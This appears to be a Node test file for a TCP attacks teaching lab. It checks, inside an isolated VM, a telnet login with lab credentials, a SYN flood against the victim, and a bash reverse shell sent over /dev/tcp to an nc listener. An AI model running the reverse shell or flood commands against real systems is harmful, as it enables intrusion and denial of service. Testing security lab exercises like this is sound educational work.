import { describe, test, before, after } from "node:test";
import assert from "node:assert/strict";
import { join } from "node:path";
import { LABS_DIR, loadLab } from "../../src/lab/load.ts";
import { run, sh } from "../../src/vm/boot.ts";
import { runCheck, startLab, type LabVm } from "../../src/vm/lab.ts";

describe("TCP Attacks lab", { timeout: 1_200_000 }, () => {
  let m: LabVm;
  before(async () => {
    m = await startLab(await loadLab(join(LABS_DIR, "tcp-attacks")));
    assert.equal(m.setup.exitCode, 0, m.setup.stdout + m.setup.stderr);
  });
  after(async () => {
    await m?.close();
  });

  test("telnet from a user to the victim logs in as seed", async () => {
    const r = await run(
      m.vm,
      `ip netns exec user1 bash -c '{ sleep 5; printf "seed\\r\\n"; sleep 5; printf "dees\\r\\n"; sleep 8; printf "echo LOGIN-OK-\\$((6*7))\\r\\n"; sleep 4; printf "exit\\r\\n"; sleep 2; } | timeout 60 telnet 10.9.0.5'`,
      { timeoutMs: 120_000 },
    );
    assert.match(r.stdout, /LOGIN-OK-42/, r.stdout + r.stderr);
  });

  test("SEED's C SYN flood fills the victim's queue (check 01)", async () => {
    await sh(m.vm, "cd /tmp && gcc -o synflood /opt/seed/lab/files/volumes/synflood.c", { timeoutMs: 120_000 });
    await sh(m.vm, "ip netns exec victim ip tcp_metrics flush; (timeout 40 /tmp/synflood 10.9.0.5 23 > /dev/null 2>&1 &)");
    let result = await runCheck(m, "01");
    for (let i = 0; i < 15 && !result.passed; i++) {
      await new Promise((r) => setTimeout(r, 2000));
      result = await runCheck(m, "01");
    }
    assert.ok(result.passed, result.hint);
  });

  test("a reverse shell from the victim passes check 04", async () => {
    await sh(m.vm, "(sleep 30 | nc -lnv 10.9.0.1 9090 > /dev/null 2>&1 &)");
    await sh(m.vm, "sleep 1; (ip netns exec victim setsid bash -c '/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1' > /dev/null 2>&1 &)");
    let result = await runCheck(m, "04");
    for (let i = 0; i < 10 && !result.passed; i++) {
      await new Promise((r) => setTimeout(r, 1000));
      result = await runCheck(m, "04");
    }
    assert.ok(result.passed, result.hint);
  });
});
